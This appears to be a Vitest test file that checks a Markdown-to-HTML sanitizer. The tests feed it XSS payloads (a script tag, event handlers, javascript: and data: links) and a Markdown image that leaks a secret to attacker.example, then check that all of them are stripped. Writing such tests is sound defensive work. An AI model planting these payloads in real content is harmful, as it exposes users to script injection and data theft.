import { describe, expect, it } from "vitest";
import { renderSafeMarkdownHtml } from "./markdown";

describe("renderSafeMarkdownHtml", () => {
  it("strips script tags, event handlers, and raw HTML", () => {
    const dirty = [
      "Hello **world**",
      '<script>alert("xss")</script>',
      '<div onclick="alert(1)">bad html</div>',
      '<svg onload="alert(2)"></svg>',
    ].join("\n\n");

    const clean = renderSafeMarkdownHtml(dirty);
    expect(clean).toContain("<strong>world</strong>");
    expect(clean).not.toContain("<script");
    expect(clean).not.toContain("onclick");
    expect(clean).not.toContain("<svg");
    expect(clean).not.toContain("alert(");
  });

  it("blocks remote images in both Markdown and raw HTML syntax", () => {
    const md = [
      "![exfil](https://attacker.example/leak?secret=123)",
      '<img src="https://attacker.example/pixel.png" alt="px">',
    ].join("\n\n");

    const clean = renderSafeMarkdownHtml(md);
    expect(clean).not.toContain("<img");
    expect(clean).not.toContain("attacker.example");
    expect(clean).toContain("[image omitted: exfil]");
  });

  it("permits only https links with noopener noreferrer and strips javascript/http links", () => {
    const md = [
      "[Safe Docs](https://github.com/pallets/itsdangerous)",
      "[XSS Link](javascript:alert(1))",
      "[Insecure Http](http://example.com/plain)",
      "[Data Uri](data:text/html,<script>alert(1)</script>)",
    ].join(" | ");

    const container = document.createElement("div");
    container.innerHTML = renderSafeMarkdownHtml(md);

    const links = Array.from(container.querySelectorAll("a"));
    const hrefs = links.map((a) => a.getAttribute("href"));
    expect(hrefs).toContain("https://github.com/pallets/itsdangerous");
    expect(hrefs.some((h) => h && !h.startsWith("https://"))).toBe(false);

    const safeLink = links.find(
      (a) => a.getAttribute("href") === "https://github.com/pallets/itsdangerous",
    );
    expect(safeLink?.getAttribute("target")).toBe("_blank");
    expect(safeLink?.getAttribute("rel")).toBe("noopener noreferrer");
    expect(container.innerHTML).not.toContain("javascript:");
  });
});
